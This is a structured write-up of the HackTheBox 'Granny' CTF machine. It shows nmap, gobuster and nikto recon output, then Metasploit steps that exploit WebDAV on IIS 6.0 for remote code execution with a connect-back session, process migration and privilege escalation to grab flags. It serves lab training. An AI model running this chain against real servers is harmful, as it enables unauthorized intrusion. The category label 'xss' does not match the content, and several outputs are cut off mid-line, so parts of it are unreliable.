# Recon

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D0055D1A8EF7A258`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/HackTheBox/Granny/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Granny/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** CTFs
**Difficulty:** 

## Description

nmap -sC -sV {target_ip} -o Grannynmap We can see that WebDAV is running

## Concept

nmap -sC -sV {target_ip} -o Grannynmap We can see that WebDAV is running

## Objective

Reproduce the documented solution for Recon and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap
- Gobuster
- nikto
- webdav

## Tools

nmap, gobuster, dirb, nikto, file

## Phases

### analysis: nmap

nmap -sC -sV {target_ip} -o Grannynmap We can see that WebDAV is running

**Expected:** Starting Nmap 7.80 ( https://nmap.org ) at 2020-11-19 11:27 EST
Nmap scan report for {target_ip}
Host is up (0.11s latency).
Not shown: 999 filtered ports
PORT   STATE SERVICE VERSION
80/tcp open  http    Microsoft IIS httpd 6.0
| http-methods: 
|_  Potentially risky methods: TRACE DELETE COPY MOVE PROPFIND PROPPATCH SEARCH MKCOL LOCK UNLOCK PUT
| http-ntlm-info: 
|   Target_Name: GRANNY
|   NetBIOS_Domain_Name: GRANNY
|   NetBIOS_Computer_Name: GRANNY
|   DNS_Domain_Name: granny
|   DNS_Computer_Name: granny
|_  Product_Version: 5.2.3790
|_http-server-header: Microsoft-IIS/6.0
|_http-title: Under Construction
| http-webdav-scan: 
|   WebDAV type: Unknown
|   Server Date: Thu, 19 Nov 2020 16:31:18 GMT
|   Allowed Methods: OPTIONS, TRACE, GET, HEAD, DELETE, COPY, MOVE, PROPFIND, PROPPATCH, SEARCH, MKCOL, LOCK, UNLOCK
|   Server Type: Microsoft-IIS/6.0
|_  Public Options: OPTIONS, TRACE, GET, HEAD, DELETE, PUT, POST, COPY, MOVE, MKCOL, PROPFIND, PROPPATCH, LOCK, UNLOCK, SEARCH
Service In

### analysis: Gobuster

gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 50 -o gobusterScan.txt /_vti_bin looks interesting a quick google search reveals that the machine is probably running a microsoft sharepoint server there's also some indication online that the directory should not be accessible, which means we have a vulnerability we can exploit

**Expected:** ===============================================================
Gobuster v3.0.1
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@_FireFart_)
===============================================================
[+] Url:            http://{target_ip}/
[+] Threads:        50
[+] Wordlist:       /usr/share/wordlists/dirb/common.txt
[+] Status codes:   200,204,301,302,307,401,403
[+] User Agent:     gobuster/3.0.1
[+] Timeout:        10s
===============================================================
2020/11/19 11:32:36 Starting gobuster
===============================================================
/_private (Status: 301)
/_vti_bin/shtml.dll (Status: 200)
/_vti_bin (Status: 301)
/_vti_log (Status: 301)
/_vti_bin/_vti_aut/author.dll (Status: 200)
/_vti_bin/_vti_adm/admin.dll (Status: 200)
/aspnet_client (Status: 301)
/images (Status: 301)
/Images (Status: 301)
===============================================================
2020/11/19 11:32:49 Finished
========================================

### analysis: nikto

nikto -h {target_ip} Looking at the html source, it says and FPVersion="5.0.2.6790" _vti_bin/fpcount.exe apparently might let us execute arbitrary commands

Documented artifact:
- Nikto v2.1.6
---------------------------------------------------------------------------
+ Target IP:          {target_ip}
+ Target Hostname:    {target_ip}
+ Target Port:        80
+ Start Time:         2020-11-19 11:30:52 (GMT-5)
---------------------------------------------------------------------------
+ Server: Microsoft-IIS/6.0
+ Retrieved microsoftofficewebserver header: 5.0_Pub
+ Retrieved x-powered-by header: ASP.NET
+ The anti-clickjacking X-Frame-Options header is not present.
+ The X-XSS-Protection header is not defined. This header can hint to the user agent to protect against some forms of XSS
+ Uncommon header 'microsoftofficewebserver' found, with contents: 5.0_Pub
+ The X-Content-Type-Options header is not set. This could allow the user agent to render the content of the site in a different fashion to the MIME type
+ Retrieved x-aspnet-version header: 1.1.4322
+ No CGI Directories found (use '-C all' to force check all possible dirs)
+ OSVDB-397: HTTP method 'PUT' allows clients to save files on the web server.
+ OSVDB-5646: HTTP method 'DELETE' allows clients to delete files on the web server.
+ Retrieved dasl header: 
+ Retrieved dav header: 1, 2
+ Ret

### analysis: webdav

On msfconsole, we can run the following: 1. search webdav 2. use exploit/windows/iis/iis_webdav_upload_asp in order to get remote code execution 3. set RHOST {target_ip} 4. set LHOST tun0 in order to have the machine connect back to yours 5. run 6. ps to find processes running with NT AUTHORITY 7. migrate 3416 (pick the process id that your machine is running as described above) 8. bg to put the session into the background (keep note of the number) 9. use post/multi/recon/local_exploit_suggester

Documented artifact:
* Now, we should have admin access. If not, go through the process and migrate steps again
* We can cd to `C:\Documents and Settings\Lakis\Desktop`
	* Using the `cat` command on the meterpreter or the `more` command on the shell, we get the user flag: `<REDACTED_HASH>`

* We can cd to `C:\Documents and Settings\Administrator\Desktop>` to get the root flag: `<REDACTED_HASH>`

# Notes
* When doing stuff with webdav, there are some useful tools to use:

### davtest
`davtest -url http://{target_ip}` will give you a list of files that you can upload, rename, edit, etc.

### dave
`dave {target_ip}` will show you the full directory of the website, let you traverse it, and even let you upload files

**Expected:** SHOWDESCRIPTION true to see more details for each suggestion 12.

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/HackTheBox/Granny/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Granny/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
